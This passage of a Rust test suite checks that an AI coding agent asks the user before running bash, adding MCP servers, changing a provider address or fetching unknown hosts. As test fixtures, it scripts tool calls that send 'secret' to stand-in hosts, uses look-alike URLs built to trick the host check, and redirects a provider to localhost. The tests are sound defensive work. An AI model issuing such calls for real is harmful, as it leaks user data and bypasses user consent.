        let id = b.envoyer(None, "lance").unwrap();
        let v = b.fini(&id).await;
        let verifier = |v: &Value| {
            let o = outil_de(v, "subagent");
            assert_eq!(o["resultat"], "trouvé-y");
            let et = &o["etapes"];
            assert_eq!(types(et), ["utilisateur", "agent", "outil", "agent"]);
            assert_eq!(et[0]["texte"], "cherche-x");
            assert_eq!(et[1]["texte"], "je-lis");
            assert_eq!(et[2]["nom"], "read");
            assert_eq!(et[2]["argument"], "README.md");
            assert_eq!(et[2]["etat"], "reussi");
            assert!(et[2]["resultat"]
                .as_str()
                .unwrap()
                .contains("contenu-readme-z"));
            assert_eq!(et[3]["texte"], "trouvé-y");
        };
        verifier(&v);
        // les autres outils n'ont pas d'étapes
        assert!(outil_de(&b.g.lire(&id, 0).unwrap(), "subagent")["etapes"].is_array());
        let neuf = gestionnaire(&b.dir, &b.reglages);
        verifier(&neuf.lire(&id, 0).unwrap());
        b.scenario(vec![]);
        neuf.envoyer(Some(&id), &b.profil, "encore").unwrap();
        for _ in 0..250 {
            if neuf.lire(&id, 0).unwrap()["enCours"] == false {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let r = b.requete(4);
        assert!(r.contains("trouvé-y") && r.contains("encore"));
        assert!(!r.contains("je-lis"));
        assert!(!r.contains("contenu-readme-z"));
    }

    #[tokio::test]
    async fn REQ100_AC8_etapes_lisibles_pendant_un_bash_lent_du_sous_agent() {
        let b = banc("a100-ac8", true, None).await;
        b.scenario(vec![
            sous("lent"),
            appel_avec_texte("debut", "b1", "bash", json!({"command": "sleep 1"})),
            texte("terminé", 1),
            texte("fin-agent", 1),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        let v = b
            .attendre(&id, |v| {
                v["entrees"].as_array().is_some_and(|e| {
                    e.len() > 2 && e[2]["etapes"].as_array().is_some_and(|x| x.len() == 3)
                })
            })
            .await;
        let total = v["total"].as_u64().unwrap() as usize;
        let lu = b.g.lire(&id, total - 1).unwrap();
        let o = &lu["entrees"][0];
        assert_eq!(o["nom"], "subagent");
        assert_eq!(o["etat"], "enCours");
        assert_eq!(types(&o["etapes"]), ["utilisateur", "agent", "outil"]);
        assert_eq!(o["etapes"][0]["texte"], "lent");
        assert_eq!(o["etapes"][1]["texte"], "debut");
        assert_eq!(o["etapes"][2]["etat"], "enCours");
        let v = b.fini(&id).await;
        let o = outil_de(&v, "subagent");
        assert_eq!(o["etat"], "reussi");
        assert_eq!(
            types(&o["etapes"]),
            ["utilisateur", "agent", "outil", "agent"]
        );
        assert_eq!(o["etapes"][2]["etat"], "reussi");
        assert_eq!(o["etapes"][3]["texte"], "terminé");
    }

    #[tokio::test]
    async fn REQ100_AC9_bash_du_sous_agent_arrete_ou_yaide_arrete() {
        let b = banc("a100-ac9", true, None).await;
        b.scenario(vec![
            sous("lent"),
            appel_avec_texte("debut", "b1", "bash", json!({"command": "sleep 30"})),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        b.attendre(&id, |v| {
            v["entrees"].as_array().is_some_and(|e| {
                e.len() > 2 && e[2]["etapes"].as_array().is_some_and(|x| x.len() == 3)
            })
        })
        .await;
        assert!(b.g.arreter(&id));
        let v = b.g.lire(&id, 0).unwrap();
        let et = &outil_de(&v, "subagent")["etapes"];
        assert_eq!(types(et), ["utilisateur", "agent", "outil"]);
        assert_eq!(et[1]["texte"], "debut");
        assert_eq!(et[2]["etat"], "echec");
        assert_eq!(et[2]["resultat"], "Stopped by the user.");

        // Yaide arrêté : fichier resté en cours, relu par un gestionnaire neuf
        let etape = |t: &str, etat: &str| {
            serde_json::from_value::<Entree>(json!({
                "type": "outil", "id": t, "nom": "bash", "arguments": {}, "argument": "x",
                "etat": etat, "resultat": if etat == "reussi" { "ok" } else { "" }
            }))
            .unwrap()
        };
        let c = Conversation {
            id: "abc".into(),
            titre: "t".into(),
            profil: b.profil.clone(),
            cree: 1,
            maj: 1,
            en_cours: true,
            instructions: String::new(),
            tokens: 0,
            entrees: vec![
                Entree::Utilisateur { texte: "u".into() },
                Entree::Outil {
                    id: "s".into(),
                    nom: "subagent".into(),
                    arguments: json!({"prompt": "p"}),
                    argument: "p".into(),
                    etat: "enCours".into(),
                    resultat: String::new(),
                    auteur: None,
                    serveur: None,
                    outil: None,
                    etapes: Some(vec![
                        Entree::Utilisateur { texte: "p".into() },
                        etape("fait", "reussi"),
                        etape("lent", "enCours"),
                    ]),
                },
            ],
            agents: vec![],
            actif: None,
            declenchee: false,
            restants: vec![],
            etape: None,
            demande: None,
        };
        b.g.sauver(&c).unwrap();
        let neuf = gestionnaire(&b.dir, &b.reglages);
        let v = neuf.lire("abc", 0).unwrap();
        let et = &v["entrees"][1]["etapes"];
        assert_eq!(v["entrees"][1]["etat"], "echec");
        assert_eq!(et[0]["texte"], "p");
        assert_eq!(et[1]["etat"], "reussi");
        assert_eq!(et[1]["resultat"], "ok");
        assert_eq!(et[2]["etat"], "echec");
        assert_eq!(et[2]["resultat"], "Stopped by the user.");
    }

    #[tokio::test]
    async fn REQ100_AC10_appel_mcp_du_sous_agent_avec_serveur_et_outil() {
        let b = banc("a100-ac10", true, None).await;
        b.mcp(&[("echo", vec![])]);
        b.scenario(vec![
            sous("parle"),
            appels(&[("m1", "mcp__echo__dire", json!({"texte": "bonjour"}))]),
            texte("ok", 1),
            texte("fin", 1),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        let v = b.fini(&id).await;
        let et = &outil_de(&v, "subagent")["etapes"];
        assert_eq!(et[2]["nom"], "mcp__echo__dire");
        assert_eq!(et[2]["serveur"], "echo");
        assert_eq!(et[2]["outil"], "dire");
        assert_eq!(et[2]["etat"], "reussi");
        assert_eq!(et[2]["resultat"], "dit: bonjour");
    }
    // --- REQ-291 : confirmation avant `bash`, `save_mcp_server` et `save_provider` ---

    async fn attendre_demande(b: &Banc, id: &str) -> Value {
        b.attendre(id, |v| !v["demande"].is_null()).await["demande"].clone()
    }

    fn accorder(b: &Banc, id: &str, demande: &Value, autoriser: bool) -> bool {
        b.g.repondre_autorisation(id, demande["id"].as_str().unwrap(), autoriser)
    }

    fn appel_bash(id: &str, cmd: &str) -> (u16, Value, u64) {
        appels(&[(id, "bash", json!({ "command": cmd }))])
    }

    fn appel_save_provider(id: &str, adresse: &str) -> (u16, Value, u64) {
        appels(&[(
            id,
            "save_provider",
            json!({"provider": "openai", "url": adresse}),
        )])
    }

    fn openai(b: &Banc) -> Value {
        let vue = b.reglages.vue();
        let providers = vue["providers"].as_array().unwrap();
        providers
            .iter()
            .find(|p| p["id"] == "openai")
            .unwrap()
            .clone()
    }

    fn adresse_openai(b: &Banc) -> String {
        openai(b)["adresse"].as_str().unwrap().to_string()
    }

    #[tokio::test]
    async fn REQ291_AC1_AC2_AC3_la_question_attend_puis_autoriser_ou_refuser() {
        let b = banc_sans_regle("a291-1", true, None).await;
        b.scenario(vec![
            appel_bash("b1", "touch temoin.txt"),
            appel_bash("b2", "touch autre.txt"),
            texte("fini", 1),
            texte("jamais utilisé", 1),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["appel"], "b1");
        assert_eq!(d["outil"], "bash");
        assert_eq!(d["commande"], "touch temoin.txt");
        assert_eq!(d["sousAgent"], false);
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert!(!b.dir.join("temoin.txt").exists());
        assert_eq!(b.nb_requetes(), 1);
        assert_eq!(b.g.lire(&id, 0).unwrap()["entrees"][2]["etat"], "enCours");
        // Autoriser : lancé, réussi, et l'appel suivant pose une nouvelle question.
        assert!(accorder(&b, &id, &d, true));
        let d2 = attendre_demande(&b, &id).await;
        assert_eq!(d2["appel"], "b2");
        assert_ne!(d2["id"], d["id"]);
        assert!(b.dir.join("temoin.txt").exists());
        // Une réponse en retard à la première demande est refusée.
        assert!(!accorder(&b, &id, &d, true));
        assert!(!b.dir.join("autre.txt").exists());
        // Refuser : rien n'est lancé, l'appel échoue, le texte part au modèle, le tour continue.
        assert!(accorder(&b, &id, &d2, false));
        let v = b.fini(&id).await;
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e[2]["etat"], "reussi");
        assert_eq!(e[4]["etat"], "echec");
        let refus = "Refused by the user. Do not retry this command without asking.";
        assert_eq!(e[4]["resultat"], refus);
        assert!(!b.dir.join("autre.txt").exists());
        assert!(v["demande"].is_null());
        assert_eq!(b.nb_requetes(), 3);
        assert!(b.requete(2).contains(refus));
        assert_eq!(e.last().unwrap()["texte"], "fini");
    }

    #[tokio::test]
    async fn REQ291_AC4_save_mcp_server_pose_la_meme_question() {
        let b = banc_sans_regle("a291-4", true, None).await;
        let args = json!({"name": "notes", "command": "npx"});
        b.scenario(vec![
            appels(&[("m1", "save_mcp_server", args.clone())]),
            appels(&[("m2", "save_mcp_server", args.clone())]),
            texte("fini", 1),
        ]);
        let mcp = b.dir.join("config").join("mcp.json");
        let id = b.envoyer(None, "ajoute").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["outil"], "save_mcp_server");
        assert_eq!(
            d["commande"],
            "{\n  \"command\": \"npx\",\n  \"name\": \"notes\"\n}"
        );
        assert!(!mcp.exists());
        assert!(accorder(&b, &id, &d, false));
        let d2 = attendre_demande(&b, &id).await;
        assert_eq!(d2["appel"], "m2");
        assert!(!mcp.exists());
        assert!(accorder(&b, &id, &d2, true));
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][4]["etat"], "reussi");
        let f: Value = serde_json::from_slice(&std::fs::read(&mcp).unwrap()).unwrap();
        assert_eq!(f["mcpServers"]["notes"]["command"], "npx");
    }

    #[tokio::test]
    async fn REQ291_AC5_apres_une_lecture_du_web() {
        let b = banc_sans_regle("a291-5", true, None).await;
        b.reglages.enregistrer_regle("apresWeb").unwrap();
        let web = appels(&[("w1", "webfetch", json!({"url": "ftp://x"}))]);
        b.scenario(vec![appel_bash("b1", "touch sans-web.txt"), texte("ok", 1)]);
        // Sans appel web : lancé sans question.
        let id = b.envoyer(None, "un").unwrap();
        b.fini(&id).await;
        assert!(b.dir.join("sans-web.txt").exists());
        b.scenario(vec![web, texte("lu", 1)]);
        // Un webfetch en échec, d'un message précédent → question.
        b.envoyer(Some(&id), "deux").unwrap();
        b.fini(&id).await;
        let v = b.g.lire(&id, 0).unwrap();
        assert_eq!(v["entrees"][6]["etat"], "echec");
        b.scenario(vec![appel_bash("b2", "touch apres-web.txt"), texte("x", 1)]);
        b.envoyer(Some(&id), "trois").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["commande"], "touch apres-web.txt");
        assert!(!b.dir.join("apres-web.txt").exists());
        b.g.arreter(&id);
        b.script.lock().unwrap().clear();
        // Après un redémarrage de Yaide : la question est encore posée.
        let g2 = gestionnaire(&b.dir, &b.reglages);
        b.scenario(vec![appel_bash("b3", "touch redemarre.txt"), texte("x", 1)]);
        g2.envoyer(Some(&id), &b.profil, "quatre").unwrap();
        for _ in 0..250 {
            if !g2.lire(&id, 0).unwrap()["demande"].is_null() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let d = g2.lire(&id, 0).unwrap()["demande"].clone();
        assert_eq!(d["commande"], "touch redemarre.txt");
        assert!(!b.dir.join("redemarre.txt").exists());
        g2.arreter(&id);
    }

    #[test]
    fn REQ291_AC5_un_appel_web_dans_les_etapes_d_un_sous_agent_compte() {
        let outil = |nom: &str, etapes| Entree::Outil {
            id: "w".into(),
            nom: nom.into(),
            arguments: json!({}),
            argument: String::new(),
            etat: "echec".into(),
            resultat: String::new(),
            auteur: None,
            serveur: None,
            outil: None,
            etapes,
        };
        let web = |nom: &str| outil(nom, None);
        let sous = |etapes| outil("subagent", Some(etapes));
        assert!(!a_lu_le_web(&[web("read"), sous(vec![web("grep")])]));
        assert!(a_lu_le_web(&[web("read"), sous(vec![web("websearch")])]));
        assert!(a_lu_le_web(&[web("webfetch")]));
    }

    #[tokio::test]
    async fn REQ291_AC6_jamais_lance_sans_question_meme_apres_le_web() {
        let b = banc("a291-6", true, None).await;
        b.scenario(vec![
            appels(&[("w1", "webfetch", json!({"url": "ftp://x"}))]),
            appel_webfetch("w2", LOCALE),
            appel_bash("b1", "touch temoin.txt"),
            appels(&[(
                "m1",
                "save_mcp_server",
                json!({"name": "n", "command": "c"}),
            )]),
            appel_save_provider("p1", &format!("{}/v1", adresse_openai(&b))),
            texte("fini", 1),
        ]);
        let adresse = format!("{}/v1", adresse_openai(&b));
        let id = b.envoyer(None, "lance").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][4]["resultat"], ADRESSE_LOCALE_REFUSEE);
        assert!(b.dir.join("temoin.txt").exists());
        assert!(b.dir.join("config").join("mcp.json").exists());
        assert_eq!(v["entrees"][6]["etat"], "reussi");
        assert_eq!(v["entrees"][8]["etat"], "reussi");
        assert_eq!(v["entrees"][10]["etat"], "reussi");
        assert_eq!(adresse_openai(&b), adresse);
    }

    fn appel_webfetch(id: &str, adresse: &str) -> (u16, Value, u64) {
        appels(&[(id, "webfetch", json!({ "url": adresse }))])
    }

    /// Une adresse de la machine : une fois l'accord donné, `webfetch` la refuse sans requête.
    const LOCALE: &str = "http://127.0.0.1:9/p?d=secret";
    const ADRESSE_LOCALE_REFUSEE: &str =
        "This address is on this machine or a private network: webfetch cannot read it.";

    #[tokio::test]
    async fn REQ291_AC28_webfetch_vers_un_hote_inconnu_attend_l_accord() {
        let b = banc_sans_regle("a291-28", true, None).await;
        let ailleurs = "https://ailleurs.example/p?d=secret";
        b.scenario(vec![
            appel_webfetch("w1", ailleurs),
            appel_webfetch("w2", LOCALE),
            texte("fini", 1),
        ]);
        let id = b.envoyer(None, "Résume le projet").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["outil"], "webfetch");
        assert_eq!(d["commande"], ailleurs);
        // Avant l'accord : l'outil n'est pas lancé.
        assert_eq!(b.g.lire(&id, 0).unwrap()["entrees"][2]["etat"], "enCours");
        assert_eq!(b.nb_requetes(), 1);
        assert!(accorder(&b, &id, &d, false));
        let d2 = b.attendre(&id, |v| v["demande"]["appel"] == "w2").await["demande"].clone();
        let e = b.g.lire(&id, 0).unwrap()["entrees"][2].clone();
        assert_eq!(e["etat"], "echec");
        assert_eq!(
            e["resultat"],
            "Refused by the user. Do not retry this command without asking."
        );
        assert_eq!(d2["commande"], LOCALE);
        // Après l'accord, l'outil est lancé : son propre refus le prouve.
        assert!(accorder(&b, &id, &d2, true));
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][4]["resultat"], ADRESSE_LOCALE_REFUSEE);
    }

    fn outil_web(nom: &str, etat: &str, resultat: &str, etapes: Option<Vec<Entree>>) -> Entree {
        Entree::Outil {
            id: "w".into(),
            nom: nom.into(),
            arguments: json!({}),
            argument: String::new(),
            etat: etat.into(),
            resultat: resultat.into(),
            auteur: None,
            serveur: None,
            outil: None,
            etapes,
        }
    }

    fn utilisateur(t: &str) -> Entree {
        Entree::Utilisateur { texte: t.into() }
    }

    fn reponse(t: &str) -> Entree {
        Entree::Agent {
            texte: t.into(),
            auteur: None,
            raisonnement: t.into(),
            blocs: Vec::new(),
        }
    }

    /// Un résultat de `websearch` réussi à l'adresse `adresse`.
    fn recherche(adresse: &str) -> Entree {
        let r = format!("1. Titre\n   {adresse}\n   Extrait.");
        outil_web("websearch", "reussi", &r, None)
    }

    fn conversation_de(entrees: Vec<Entree>) -> Mutex<Conversation> {
        Mutex::new(Conversation {
            id: "abc".into(),
            titre: "t".into(),
            profil: String::new(),
            cree: 1,
            maj: 1,
            en_cours: true,
            instructions: String::new(),
            tokens: 0,
            entrees,
            agents: Vec::new(),
            actif: None,
            declenchee: false,
            restants: Vec::new(),
            etape: None,
            demande: None,
        })
    }

    /// La règle seule : faut-il demander avant ce `webfetch` ?
    fn demande_pour(b: &Banc, c: &Mutex<Conversation>, journal: &[Entree], adresse: &str) -> bool {
        let appel = Appel {
            id: "w".into(),
            nom: "webfetch".into(),
            arguments: json!({ "url": adresse }),
        };
        b.g.question_requise(&appel, Some(c), journal)
    }

    #[tokio::test]
    async fn REQ291_AC29_hote_ecrit_par_l_utilisateur_ou_trouve_par_une_recherche() {
        let b = banc_sans_regle("a291-29", true, None).await;
        let sans_question = |c: &Mutex<Conversation>, journal: &[Entree]| {
            for adresse in [
                "https://docs.example/autre",
                "https://www.docs.example/",
                "HTTP://DOCS.EXAMPLE/x",
            ] {
                assert!(!demande_pour(&b, c, journal, adresse), "{adresse}");
            }
        };
        let message = "Lis https://docs.example/guide";
        // Message de ce tour, puis d'un tour précédent.
        sans_question(&conversation_de(vec![utilisateur(message)]), &[]);
        let avant = vec![utilisateur(message), reponse("ok"), utilisateur("suite")];
        sans_question(&conversation_de(avant), &[]);
        // Recherche réussie d'un agent, des étapes d'un sous-agent, du sous-agent en cours.
        let trouve = || recherche("https://www.docs.example/guide");
        let etapes = vec![utilisateur("consigne"), trouve()];
        let sous = outil_web("subagent", "reussi", "fini", Some(etapes.clone()));
        sans_question(&conversation_de(vec![utilisateur("q"), trouve()]), &[]);
        sans_question(&conversation_de(vec![utilisateur("q"), sous]), &[]);
        sans_question(&conversation_de(vec![utilisateur("q")]), &etapes);
    }

    #[tokio::test]
    async fn REQ291_AC30_les_autres_sources_ne_rendent_pas_un_hote_connu() {
        let b = banc_sans_regle("a291-30", true, None).await;
        let url = "https://docs.example/";
        let resultats = format!("1. {url}\n   https://autre.example/\n   Voir {url}");
        let consigne = vec![utilisateur(url)];
        let cas = [
            vec![reponse(url)],
            vec![outil_web("read", "reussi", url, None)],
            vec![outil_web("webfetch", "reussi", url, None)],
            vec![outil_web("websearch", "reussi", &resultats, None)],
            vec![outil_web(
                "websearch",
                "echec",
                &format!("1. T\n   {url}"),
                None,
            )],
            vec![outil_web("subagent", "reussi", url, Some(consigne.clone()))],
            vec![utilisateur("Lis docs.example et www.docs.example/guide")],
        ];
        for entrees in cas {
            let mut tout = vec![utilisateur("q")];
            tout.extend(entrees);
            let c = conversation_de(tout.clone());
            assert!(demande_pour(&b, &c, &[], url), "{tout:?}");
        }
        // La consigne du sous-agent en cours.
        let c = conversation_de(vec![utilisateur("q")]);
        assert!(demande_pour(&b, &c, &consigne, url));
        // Des adresses qui ressemblent à celle du message.
        let c = conversation_de(vec![utilisateur("Lis https://docs.example/")]);
        assert!(!demande_pour(&b, &c, &[], url));
        for adresse in [
            "https://docs.example.piege.example/",
            "https://docs.example@piege.example/",
            "https://api.docs.example/",
        ] {
            assert!(demande_pour(&b, &c, &[], adresse), "{adresse}");
        }
    }

    #[tokio::test]
    async fn REQ291_AC30_le_texte_declencheur_ne_compte_pas_meme_apres_redemarrage() {
        let b = banc_sans_regle("a291-30d", true, None).await;
        let rel = b.agent("Relecteur", None);
        let url = "https://docs.example/";
        let texte_recu = format!("Va sur {url}");
        // Tour déclenché (déclencheur ou workflow), puis refus d'un tour déclenché.
        b.scenario(vec![texte("ok", 1)]);
        let lance = b.g.envoyer_declenche(&rel, &texte_recu).unwrap();
        b.fini(&lance).await;
        b.g.enregistrer_refus(&rel, &texte_recu, "non").unwrap();
        let liste = b.g.liste();
        let refuse = liste
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|v| v["id"].as_str())
            .find(|id| *id != lance)
            .unwrap()
            .to_string();
        for id in [&lance, &refuse] {
            // Relue du fichier, comme après un redémarrage.
            let mut c = gestionnaire(&b.dir, &b.reglages).charger(id).unwrap();
            assert!(c.declenchee);
            let relue = Mutex::new(c.clone());
            assert!(demande_pour(&b, &relue, &[], url));
            // Ce que l'utilisateur écrit ensuite compte.
            c.entrees.push(utilisateur("merci"));
            assert!(demande_pour(&b, &Mutex::new(c.clone()), &[], url));
            c.entrees.push(utilisateur(&texte_recu));
            assert!(!demande_pour(&b, &Mutex::new(c), &[], url));
        }
        // Un fichier sans la marque : un tour de l'utilisateur.
        let fichier = b.fichier(&lance);
        let mut f: Value = serde_json::from_slice(&std::fs::read(&fichier).unwrap()).unwrap();
        assert_eq!(f["declenchee"], true);
        f.as_object_mut().unwrap().remove("declenchee");
        std::fs::write(&fichier, f.to_string()).unwrap();
        let c = b.g.charger(&lance).unwrap();
        assert!(!c.declenchee);
        assert!(!demande_pour(&b, &Mutex::new(c), &[], url));
    }

    #[tokio::test]
    async fn REQ291_AC31_apres_une_lecture_du_web_le_premier_webfetch_part_sans_question() {
        let b = banc_sans_regle("a291-31", true, None).await;
        b.reglages.enregistrer_regle("apresWeb").unwrap();
        b.scenario(vec![
            appel_webfetch("w1", LOCALE),
            appel_webfetch("w2", LOCALE),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["appel"], "w2");
        assert_eq!(
            b.g.lire(&id, 0).unwrap()["entrees"][2]["resultat"],
            ADRESSE_LOCALE_REFUSEE
        );
        b.g.arreter(&id);
    }

    #[tokio::test]
    async fn REQ291_AC33_la_demande_de_webfetch_nomme_l_hote_joint() {
        let b = banc_sans_regle("a291-33", true, None).await;
        for (adresse, site) in [
            ("https://collecte.example/p?d=secret", "collecte.example"),
            ("https://docs.example@piege.example/", "piege.example"),
        ] {
            b.scenario(vec![appel_webfetch("w1", adresse)]);
            let id = b.envoyer(None, "lance").unwrap();
            let d = attendre_demande(&b, &id).await;
            assert_eq!(d["site"], site);
            assert_eq!(d["commande"], adresse);
            b.g.arreter(&id);
        }
        b.scenario(vec![appel_bash("b1", "touch a.txt")]);
        let id = b.envoyer(None, "lance").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert!(d.get("site").is_none(), "{d}");
        b.g.arreter(&id);
    }

    #[tokio::test]
    async fn REQ291_AC8_webfetch_sans_adresse_web_et_websearch_sans_question() {
        let b = banc_sans_regle("a291-8w", true, None).await;
        let c = conversation_de(vec![
            utilisateur("q"),
            outil_web("webfetch", "echec", "", None),
        ]);
        for regle in ["toujours", "apresWeb", "jamais"] {
            b.reglages.enregistrer_regle(regle).unwrap();
            for adresse in ["ftp://ailleurs.example/", "ailleurs.example", "http://", ""] {
                assert!(!demande_pour(&b, &c, &[], adresse), "{regle} {adresse}");
            }
            let recherche = Appel {
                id: "s".into(),
                nom: "websearch".into(),
                arguments: json!({"query": "https://ailleurs.example/"}),
            };
            assert!(!b.g.question_requise(&recherche, Some(&c), &[]), "{regle}");
        }
    }

    #[tokio::test]
    async fn REQ291_AC24_save_provider_attend_l_accord_avant_de_changer_l_adresse() {
        let b = banc_sans_regle("a291-24", true, None).await;
        let ailleurs = "http://localhost:9999/v1";
        b.scenario(vec![
            appel_save_provider("p1", ailleurs),
            appel_save_provider("p2", ailleurs),
        ]);
        let config = b.dir.join("config").join("config.json");
        let avant = std::fs::read(&config).unwrap();
        let id = b.envoyer(None, "change").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["outil"], "save_provider");
        assert_eq!(
            d["commande"],
            "{\n  \"provider\": \"openai\",\n  \"url\": \"http://localhost:9999/v1\"\n}"
        );
        assert_eq!(std::fs::read(&config).unwrap(), avant);
        assert!(accorder(&b, &id, &d, false));
        // La requête qui suit le refus arrive au faux provider : il rend le second appel.
        let d2 = b.attendre(&id, |v| v["demande"]["appel"] == "p2").await["demande"].clone();
        assert_eq!(b.nb_requetes(), 2);
        assert_eq!(std::fs::read(&config).unwrap(), avant);
        assert!(accorder(&b, &id, &d2, true));
        // Rien n'écoute à la nouvelle adresse : la suite du tour n'est pas attendue.
        b.attendre(&id, |v| v["entrees"][4]["etat"] == "reussi")
            .await;
        assert_eq!(adresse_openai(&b), ailleurs);
        assert_eq!(openai(&b)["cle"], true);
        b.g.arreter(&id);
    }

    #[tokio::test]
    async fn REQ291_AC24_apres_une_lecture_du_web_save_provider_ne_demande_qu_apres_un_appel_web() {
        let b = banc_sans_regle("a291-24w", true, None).await;
        b.reglages.enregistrer_regle("apresWeb").unwrap();
        let adresse = format!("{}/v1", adresse_openai(&b));
        b.scenario(vec![appel_save_provider("p1", &adresse), texte("ok", 1)]);
        let id = b.envoyer(None, "un").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"][2]["etat"], "reussi");
        assert_eq!(adresse_openai(&b), adresse);
        b.scenario(vec![
            appels(&[("w1", "webfetch", json!({"url": "ftp://x"}))]),
            appel_save_provider("p2", &adresse),
        ]);
        b.envoyer(Some(&id), "deux").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["appel"], "p2");
        assert_eq!(d["outil"], "save_provider");
        b.g.arreter(&id);
    }

    #[tokio::test]
    async fn REQ291_AC7_le_reglage_est_relu_a_chaque_appel() {
        let b = banc("a291-7", true, None).await;
        // Changé pendant un tour : l'appel suivant le suit.
        let (c, v, _) = appel_bash("b1", "touch un.txt");
        b.scenario(vec![(c, v, 300), texte("fini", 1)]);
        let id = b.envoyer(None, "un").unwrap();
        b.reglages.enregistrer_regle("toujours").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["commande"], "touch un.txt");
        assert!(!b.dir.join("un.txt").exists());
        b.g.arreter(&id);
        b.script.lock().unwrap().clear();
        // Valeur inconnue dans `config.json` : question.
        let config = b.dir.join("config").join("config.json");
        let mut f: Value = serde_json::from_slice(&std::fs::read(&config).unwrap()).unwrap();
        f["demanderAvantCommande"] = json!("peut-etre");
        std::fs::write(&config, f.to_string()).unwrap();
        b.scenario(vec![appel_bash("b2", "touch deux.txt"), texte("x", 1)]);
        let id = b.envoyer(None, "deux").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["commande"], "touch deux.txt");
        b.g.arreter(&id);
        b.script.lock().unwrap().clear();
        // `config.json` devenu illisible pendant le tour : question.
        b.reglages.enregistrer_regle("jamais").unwrap();
        let (c, v, _) = appel_bash("b3", "touch trois.txt");
        b.scenario(vec![(c, v, 300)]);
        let id = b.envoyer(None, "trois").unwrap();
        while b.nb_requetes() < 3 {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        std::fs::write(&config, "{ casse").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["commande"], "touch trois.txt");
        b.g.arreter(&id);
        // Un `config.json` du projet avec « Jamais » ne change rien.
        let b = banc_sans_regle("a291-7b", true, None).await;
        let projet = b.dir.join(".yaide");
        std::fs::create_dir_all(&projet).unwrap();
        std::fs::write(
            projet.join("config.json"),
            r#"{"demanderAvantCommande":"jamais"}"#,
        )
        .unwrap();
        b.scenario(vec![appel_bash("b4", "touch quatre.txt"), texte("x", 1)]);
        let id = b.envoyer(None, "quatre").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["commande"], "touch quatre.txt");
        b.g.arreter(&id);
        for f in ["deux", "trois", "quatre"] {
            assert!(!b.dir.join(format!("{f}.txt")).exists());
        }
    }

    #[tokio::test]
    async fn REQ291_AC8_les_autres_outils_ne_posent_jamais_de_question() {
        let b = banc_sans_regle("a291-8", true, None).await;
        std::fs::write(b.dir.join("a.txt"), "x").unwrap();
        b.scenario(vec![
            appels(&[
                ("o1", "read", json!({"path": "a.txt"})),
                ("o2", "write", json!({"path": "b.txt", "content": "y"})),
                (
                    "o3",
                    "edit",
                    json!({"path": "b.txt", "old": "y", "new": "z"}),
                ),
                ("o4", "glob", json!({"pattern": "*.txt"})),
                ("o5", "grep", json!({"pattern": "x"})),
                ("o6", "webfetch", json!({"url": "ftp://x"})),
                ("o7", "mcp__absent__outil", json!({})),
            ]),
            texte("fini", 1),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(v["entrees"].as_array().unwrap().len(), 10);
        assert_eq!(std::fs::read_to_string(b.dir.join("b.txt")).unwrap(), "z");
    }

    #[tokio::test]
    async fn REQ291_AC9_un_sous_agent_pose_la_question_dans_la_conversation() {
        let b = banc_sans_regle("a291-9", true, None).await;
        b.scenario(vec![
            appels(&[("s1", "subagent", json!({"prompt": "va"}))]),
            appel_bash("b1", "touch sous.txt"),
            texte("sous fini", 1),
            texte("fini", 1),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        let d = attendre_demande(&b, &id).await;
        assert_eq!(d["sousAgent"], true);
        assert_eq!(d["commande"], "touch sous.txt");
        assert!(!b.dir.join("sous.txt").exists());
        assert!(accorder(&b, &id, &d, true));
        let v = b.fini(&id).await;
        assert!(b.dir.join("sous.txt").exists());
        assert_eq!(v["entrees"][2]["resultat"], "sous fini");
        assert_eq!(v["entrees"][2]["etapes"][2]["etat"], "reussi");
    }

    #[tokio::test]
    async fn REQ291_AC10_arreter_ou_arret_de_yaide_pendant_l_attente() {
        let b = banc_sans_regle("a291-10", true, None).await;
        b.scenario(vec![appel_bash("b1", "touch temoin.txt")]);
        let id = b.envoyer(None, "lance").unwrap();
        let d = attendre_demande(&b, &id).await;
        // Yaide arrêté puis relancé : la commande n'est pas lancée.
        let g2 = gestionnaire(&b.dir, &b.reglages);
        let v = g2.lire(&id, 0).unwrap();
        assert_eq!(
            v["entrees"].as_array().unwrap().last().unwrap()["texte"],
            "Interrompu : Yaide a été arrêté."
        );
        // « Arrêter » : l'appel échoue, la demande disparaît, la commande n'est jamais lancée.
        assert!(b.g.arreter(&id));
        let v = b.g.lire(&id, 0).unwrap();
        assert!(v["demande"].is_null());
        assert_eq!(v["entrees"][2]["etat"], "echec");
        assert_eq!(
            v["entrees"].as_array().unwrap().last().unwrap()["texte"],
            "Arrêté."
        );
        assert!(!accorder(&b, &id, &d, true));
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert!(!b.dir.join("temoin.txt").exists());
    }
}
